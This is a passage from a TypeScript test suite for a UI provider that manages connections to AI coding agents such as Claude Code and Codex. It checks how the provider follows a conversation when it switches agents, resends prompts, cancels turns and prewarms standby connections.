    expect(entry()).toMatchObject({ connectionId: NEW, agentType: "codex" })
  })

  it("keeps the connection when the page hears of the agent later", async () => {
    await mountProvider()
    await openOnClaude()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x", "sess-2", 42)
    })

    expect(entry()?.connectionId).toBe(OLD)
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("goes by the agent that runs it, not by the one it was with", async () => {
    // Claude is off by now, which matters no more.
    await mountProvider()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    h.acpGetAgentStatus.mockImplementation(async (agent) => ({
      agent_type: agent,
      enabled: agent === "codex",
      available: true,
    }))
    await openOnClaude()

    expect(entry()).toMatchObject({ connectionId: NEW, isViewer: true })
    expect(h.store!.getConnectError(TAB)).toBeUndefined()
  })

  it("sends a message where the conversation went, once", async () => {
    await mountProvider()
    await openOnClaude()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    prompts.mockRejectedValueOnce(REPLACED)

    await act(async () => {
      await expect(
        h.actions!.sendPrompt(TAB, text, {
          conversationId: 42,
          clientMessageId: "m-1",
        })
      ).resolves.toBe(true)
    })

    expect(prompts.mock.calls.map(([id]) => id)).toEqual([OLD, NEW])
    expect(prompts.mock.calls[1]![2]).toMatchObject({ clientMessageId: "m-1" })
    expect(entry()?.connectionId).toBe(NEW)

    // Not over and over.
    prompts.mockRejectedValue(REPLACED)
    await act(async () => {
      await expect(
        h.actions!.sendPrompt(TAB, text, { conversationId: 42 })
      ).rejects.toBe(REPLACED)
    })
    expect(prompts).toHaveBeenCalledTimes(3)
  })

  it("stops the turn where it runs", async () => {
    await mountProvider()
    await openOnClaude()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    h.acpCancel.mockRejectedValueOnce(REPLACED)
    await act(async () => {
      await h.actions!.cancel(TAB)
    })

    expect(h.acpCancel).toHaveBeenLastCalledWith(NEW)
  })

  it("keeps an option of the agent before off the new one", async () => {
    await mountProvider()
    await openOnClaude()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    vi.mocked(acpSetConfigOption).mockReset()
    vi.mocked(acpSetConfigOption).mockRejectedValueOnce(REPLACED)
    await act(async () => {
      await expect(
        h.actions!.setConfigOption(TAB, "model", "opus")
      ).resolves.toBe(false)
    })

    expect(acpSetConfigOption).toHaveBeenCalledTimes(1)
    expect(entry()?.connectionId).toBe(NEW)
    vi.mocked(acpSetConfigOption).mockReset()
  })

  it("controls the goal of the connection asked for, or none", async () => {
    await mountProvider()
    act(() => h.actions!.setActiveKey(TAB))
    await openOnClaude()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    await act(async () => latestAttachHandlers().onDetached("connection_gone"))
    expect(entry()?.connectionId).toBe(NEW)

    vi.mocked(acpGoalControl).mockReset()
    await act(async () => h.actions!.goalControl(TAB, OLD, "resume"))
    expect(acpGoalControl).not.toHaveBeenCalled()
    await act(async () => h.actions!.goalControl(TAB, NEW, "resume"))
    expect(acpGoalControl).toHaveBeenCalledExactlyOnceWith(NEW, "resume")
  })

  it("goes along when the conversation is told to have changed meanwhile", async () => {
    await mountProvider()
    h.store!.subscribeKey(TAB, () => {})
    await openOnClaude()
    const handlers = latestAttachHandlers()
    let answer: () => void = () => {}
    h.acpFollowConversation.mockReturnValue(
      new Promise((resolve) => {
        answer = () => resolve(onCodex(NEW))
      })
    )
    await act(async () => handlers.onEvent(replacedAt(1)))
    await sourceChanged()
    await act(async () => answer())

    expect(entry()).toMatchObject({ connectionId: NEW, isViewer: false })
  })

  it("has the conversation read again where the news of the change was missed", async () => {
    vi.mocked(getConversationSource).mockReset()
    vi.mocked(getConversationSource).mockResolvedValue({
      conversation_id: 42,
      instance: "codex",
    })
    const source = (instance: string) =>
      useConversationSourceStore.setState({
        sources: { 42: { conversation_id: 42, instance } },
      })
    source("claude_code")
    await mountProvider()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    await openOnClaude()

    expect(entry()).toMatchObject({ connectionId: NEW, agentType: "codex" })
    expect(getConversationSource).toHaveBeenCalledExactlyOnceWith(42)
    const { sources } = useConversationSourceStore.getState()
    expect(sources[42]?.instance).toBe("codex")
    resetConversationSourcesForTest()
  })

  describe("while the agent before can't start any more", () => {
    /** The surface as its failed connect left it. */
    async function openFails() {
      await mountProvider()
      h.store!.subscribeKey(TAB, () => {})
      h.acpConnect.mockRejectedValue(new Error("claude is gone"))
      await act(async () => {
        await expect(
          h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        ).rejects.toThrow("claude is gone")
      })
      expect(entry()).toBeUndefined()
    }

    it("sends to the other by the conversation alone, and shows its connection meanwhile", async () => {
      await openFails()
      let answer: () => void = () => {}
      prompts.mockReturnValue(
        new Promise((resolve) => {
          answer = () => resolve({ kind: "admitted", conversationId: 42 })
        })
      )
      let sent: Promise<boolean> | undefined
      await act(async () => {
        sent = h.actions!.sendPrompt(TAB, text, {
          conversationId: 42,
          goesTo: "codex",
        })
      })
      expect(prompts.mock.calls[0]!.slice(0, 2)).toEqual([null, text])
      expect(prompts.mock.calls[0]![2]).toMatchObject({ conversationId: 42 })
      expect(h.store!.getConnectPending(TAB)?.agentType).toBe("codex")

      // Before the message is out: the agent may ask something first.
      h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
      await sourceChanged()
      expect(entry()).toMatchObject({
        connectionId: NEW,
        agentType: "codex",
        isViewer: false,
      })
      expect(h.store!.getConnectError(TAB)).toBeUndefined()

      const attached = h.attach.mock.calls.length
      await act(async () => {
        answer()
        await expect(sent).resolves.toBe(true)
      })
      expect(h.attach).toHaveBeenCalledTimes(attached)
      expect(h.store!.getConnectPending(TAB)).toBeUndefined()
    })

    it("shows its connection where nothing was ever opened, too", async () => {
      // As on a page that knew that the agent before is signed out.
      await mountProvider()
      h.store!.subscribeKey(TAB, () => {})
      let answer: () => void = () => {}
      prompts.mockReturnValue(
        new Promise((resolve) => {
          answer = () => resolve({ kind: "admitted", conversationId: 42 })
        })
      )
      let sent: Promise<boolean> | undefined
      await act(async () => {
        sent = h.actions!.sendPrompt(TAB, text, {
          conversationId: 42,
          goesTo: "codex",
          workingDir: "/tmp/x",
        })
      })
      h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
      await sourceChanged()
      expect(entry()).toMatchObject({
        connectionId: NEW,
        agentType: "codex",
        workingDir: "/tmp/x",
      })
      await act(async () => {
        answer()
        await expect(sent).resolves.toBe(true)
      })
    })

    it("owns what its message started, however it finds it", async () => {
      await openFails()
      h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
      // The news of the change was missed.
      await act(async () => {
        await h.actions!.sendPrompt(TAB, text, {
          conversationId: 42,
          goesTo: "codex",
        })
      })
      expect(entry()).toMatchObject({ connectionId: NEW, isViewer: false })
      // Closed, it takes the agent along.
      await act(async () => h.actions!.disconnect(TAB))
      expect(h.acpDisconnect).toHaveBeenCalledWith(NEW)

      // The page opened the conversation again meanwhile.
      let answer: () => void = () => {}
      prompts.mockReturnValue(
        new Promise((resolve) => {
          answer = () => resolve({ kind: "admitted", conversationId: 42 })
        })
      )
      let sent: Promise<boolean> | undefined
      await act(async () => {
        sent = h.actions!.sendPrompt(TAB, text, {
          conversationId: 42,
          goesTo: "codex",
        })
      })
      await act(async () => {
        await h.actions!.connect(TAB, "codex", "/tmp/x", undefined, 42)
      })
      expect(entry()).toMatchObject({ connectionId: NEW, isViewer: false })
      await act(async () => {
        answer()
        await sent
      })
      expect(entry()).toMatchObject({ connectionId: NEW, isViewer: false })
    })

    it("comes back when the other can't start either", async () => {
      await openFails()
      const refusal = { code: "source_not_switched", params: { to: "codex" } }
      prompts.mockRejectedValue(refusal)
      await act(async () => {
        await expect(
          h.actions!.sendPrompt(TAB, text, {
            conversationId: 42,
            goesTo: "codex",
          })
        ).rejects.toBe(refusal)
      })
      expect(h.store!.getConnectPending(TAB)).toBeUndefined()
      expect(entry()).toBeUndefined()
    })

    it("sends nothing that way to the agent it is with", async () => {
      await openFails()
      await act(async () => {
        await expect(
          h.actions!.sendPrompt(TAB, text, { conversationId: 42 })
        ).resolves.toBe(false)
      })
      expect(prompts).not.toHaveBeenCalled()
    })

    it("shows what another window started", async () => {
      await openFails()
      await sourceChanged()
      expect(entry()).toBeUndefined()

      h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
      await sourceChanged()
      expect(entry()).toMatchObject({ connectionId: NEW, isViewer: true })
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
    })
  })
})

describe("standby prewarm & draft recycle", () => {
  it("recycles a ready, unsent draft connection when switching agents", async () => {
    await mountProvider()
    h.eventStreamValue = null
    h.acpConnect
      .mockResolvedValueOnce(opened("agy-draft"))
      .mockResolvedValueOnce(opened("claude-draft"))
    h.acpGetSessionSnapshot.mockResolvedValueOnce({
      connection_id: "agy-draft",
      agent_type: "antigravity",
      status: "connected",
      selectors_ready: true,
    })
    h.denormalizeSnapshot.mockReturnValueOnce({
      connectionId: "agy-draft",
      status: "connected",
      hasPrompted: false,
      sessionId: "sess-1",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      promptSuggestion: null,
      remoteControl: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: true,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      lastErrorCode: null,
      lastErrorLevel: "error",
      eventSeq: 3,
      agentsAtWork: [],
      agentsMail: false,
      agentsAsks: false,
    })

    await act(async () => {
      await h.actions!.connect("new-tab", "antigravity", "/tmp/proj")
    })
    expect(h.store!.getConnection("new-tab")?.selectorsReady).toBe(true)

    h.acpGetSessionSnapshot.mockResolvedValueOnce(null)
    await act(async () => {
      await h.actions!.connect("new-tab", "claude_code", "/tmp/proj")
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("agy-draft", false, true)
  })

  it("triggers background standby prewarm after connecting an existing conversation", async () => {
    await mountProvider()
    h.acpFollowConversation.mockResolvedValueOnce(null)
    h.acpConnect.mockResolvedValueOnce(opened("existing-conn"))

    await act(async () => {
      await h.actions!.connect(
        "conv-1-antigravity-99",
        "antigravity",
        "/tmp/proj",
        "ext-99",
        99
      )
    })

    expect(h.acpPrewarm).toHaveBeenCalledWith(
      "antigravity",
      "/tmp/proj",
      undefined,
      {}
    )
  })
})
